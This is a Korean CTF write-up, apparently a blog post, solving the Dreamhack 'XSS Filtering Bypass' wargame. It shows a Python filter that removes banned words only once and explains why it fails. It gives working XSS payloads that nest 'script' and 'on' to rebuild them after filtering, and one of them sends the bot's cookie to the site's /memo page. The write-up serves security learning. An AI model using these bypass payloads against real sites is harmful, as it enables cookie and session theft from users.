---
title: "Dreamhack XSS Filtering Bypass"
category: "ctf-wargame"
date: "2025-12-22"
summary: "script와 on을 한 번만 지우는 필터라 sscriptcript, locatioonn처럼 끼워 넣어 쿠키를 memo로 보냈다."
tags: ["Wargame","Dreamhack","웹 보안","XSS"]
status: "published"
---

`/flag`에 값을 보내면 봇이 플래그 쿠키를 들고 `/vuln?param=<값>`을 연다. `/vuln`은 필터를 거친 입력을 그대로 출력한다. 쿠키를 `/memo`로 보내면 된다.

```py
def xss_filter(text):
    _filter = ["script", "on", "javascript:"]
    for f in _filter:
        if f in text.lower():
            text = text.replace(f, "")
    return text
```

## 시도

필터 우회 말고는 아는 방법이 없어서 script부터 우회해 봤다.

```html
<sscriptcript>alert(1)</sscriptcript>
```

`/flag`에 넣으니 good이 떴다. 가운데 script가 지워지면 앞의 s와 뒤의 cript가 붙어서 다시 script가 된다.

## 풀이

쿠키를 보내려면 `location`도 써야 하는데 그 안에 on이 들어 있다. 같은 방식으로 on도 끼워 넣었다.

```html
<sscriptcript>locatioonn.href="/memo?memo="+document.cookie;</sscriptcript>
```

제출하고 `/memo`를 열어 보니 봇의 쿠키, 즉 플래그가 적혀 있었다.

## 원인

필터는 `text.lower()`로 금지어가 있는지 검사하지만, 지우는 건 원본 문자열에 `replace()`로 한 번만 한다. 그래서 지운 뒤에 금지어가 다시 만들어지고, 대소문자를 섞으면 검사에는 걸려도 지워지지 않는다.
